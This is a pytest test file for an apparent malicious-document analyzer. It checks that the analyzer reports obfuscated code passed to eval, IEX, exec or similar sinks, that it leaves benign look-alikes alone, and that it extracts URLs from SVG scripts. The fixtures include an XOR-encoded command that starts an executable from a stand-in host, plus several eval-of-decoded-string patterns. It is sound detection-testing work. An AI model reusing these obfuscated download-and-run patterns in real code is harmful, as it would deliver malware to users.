"""Code that runs and could not be worked out is said, with its line; ordinary scripts are left alone (resolve/lost.py)."""

from __future__ import annotations

import sys
from pathlib import Path

import pytest

from docutracex import story, verdict
from docutracex.parsers import javascript
from docutracex.resolve import js_eval, lost, ps_eval, py_eval, vbs_eval
from docutracex.resolve.sinks import Sinks

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
import make_samples as ms  # noqa: E402

HIDDEN = bytes(c ^ 90 for c in b"start http://cdn-update.example.net/factura.exe and nothing else at all, really").hex()


@pytest.mark.parametrize(("lang", "code"), [
    ("js", f"const a = '{HIDDEN}';\nconst b = visor(a);\neval(b);\n"),
    ("js", f"const a = '{HIDDEN}';\n\n(0, eval)(visor(a));\n"),
    ("js", f"const a = '{HIDDEN}';\nconst vm = require('vm');\nvm.runInThisContext(visor(a));\n"),
    ("js", f"const a = '{HIDDEN}';\nconst b = visor(a);\nnew Function(b)();\n"),
    ("ps", f"$a = '{HIDDEN}'\n$b = Visor $a\nIEX $b\n"),
    ("ps", f"$a = '{HIDDEN}'\n$b = Visor $a\n[scriptblock]::Create($b).Invoke()\n"),
    ("py", f"a = '{HIDDEN}'\nb = visor(a)\nexec(b)\n"),
    ("vbs", f'a = "{HIDDEN}"\nb = Visor(a)\nExecuteGlobal b\n'),
    ("php", f"$a = '{HIDDEN}';\n$b = visor($a);\neval($b);\n"),
    ("lua", f"local a = '{HIDDEN}'\nlocal b = visor(a)\nload(b)()\n"),
])
def test_says_the_line(lang: str, code: str) -> None:
    f = lost.finding(code, lang, Sinks(lang))
    assert f and f["rule"] == f"{lang}_code_not_followed" and f["severity"] == "medium" and f["detail"].startswith("line 3: "), f


@pytest.mark.parametrize(("lang", "code"), [
    ("js", "// eval(b)\nvar s = 'eval(b)';\nmodel.eval(b);\nfunction medieval(b) { return b }\nmedieval(s);\n"),
    ("js", "var root = Function('return this')();\nvar x = eval('1 + 1');\n"),
    ("ps", "# iex $b\nWrite-Host 'iex $b'\nSet-Alias iex Invoke-Expression\nfunction Invoke-Expression2 { }\n"),
    ("py", "'''exec(b)'''\ncursor.exec(b)\nre.compile(b)\ndf.eval(b)\n"),
    ("vbs", "' Execute b\ns = \"Execute b\"\ncn.Execute sql\nExecute = 3\n"),
])
def test_ordinary_code_is_left_alone(lang: str, code: str) -> None:
    assert lost.finding(code, lang, Sinks(lang)) is None


@pytest.mark.parametrize(("lang", "resolve", "code"), [
    ("js", js_eval.resolve, "var a = 'cnVuKDEpOw==';\nvar b = atob(a);\neval(b);\n"),
    ("ps", ps_eval.resolve, "$a = 'ZGly'\n$b = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a))\niex $b\n"),
    ("py", py_eval.resolve, "import base64\na = 'cHJpbnQoMSk='\nexec(base64.b64decode(a))\n"),
    ("vbs", vbs_eval.resolve, 'a = "1 = x"\nb = StrReverse(a)\nExecute b\n'),
])
def test_what_was_resolved_is_not_said_to_be_lost(lang: str, resolve, code: str) -> None:  # noqa: ANN001
    sinks = resolve(code, "x")
    assert sinks.stages and lost.finding(code, lang, sinks) is None


def test_a_short_script_without_packed_text_is_only_low() -> None:
    f = lost.finding("const b = visor(1);\nconst c = 2;\neval(b);\n", "js", Sinks("js"))
    assert f and f["severity"] == "low"


def _engine(name: str, blob: bytes, tmp_path: Path) -> dict:
    p = tmp_path / name
    p.write_bytes(blob)
    return javascript.analyze(p, tmp_path / "none", {}, run_sandbox=False)


def test_the_module_sample_leaves_the_case_open(tmp_path: Path) -> None:
    r = _engine("sample_code_not_followed.mjs", ms.code_not_followed_mjs(), tmp_path)
    (f,) = [x for x in r["findings"] if x["rule"] == "js_code_not_followed"]
    assert "line 7" in f["detail"] and f["severity"] == "medium"
    fs = [{**x, "id": str(i)} for i, x in enumerate(r["findings"])]
    v = verdict.build(fs, {"javascript": r})
    assert v["level"] == "inconclusive" and v["unread"]
    told = story.build(fs, {"javascript": r}, [], "sample_code_not_followed.mjs", v["level"])["missing"]
    assert [x["text"] for x in told if "at line 7 could not be worked out" in x["text"]] and len(told) == 1


@pytest.mark.parametrize("how", ["cdata", "entities", "data", "onload"])
def test_the_script_of_an_svg_is_read_however_it_is_written(tmp_path: Path, how: str) -> None:
    r = _engine("sample_svg_script.svg", ms.svg_script_code(how), tmp_path)
    urls = [d["url"] for s in r["scripts"] for d in (s.get("resolution") or {}).get("downloads", [])]
    assert "https://facturas-portal.example.net/acceso?id=2026-0205" in urls, r["scripts"]


def test_the_code_of_a_page_keeps_its_entities() -> None:
    assert javascript.scripts_from_html("<script>var a = '&lt;b&gt;';</script>") == ["var a = '&lt;b&gt;';"]
    assert javascript.scripts_from_html("<script>//<![CDATA[\nvar a = 1;\n//]]></script>") == ["\nvar a = 1;\n"]
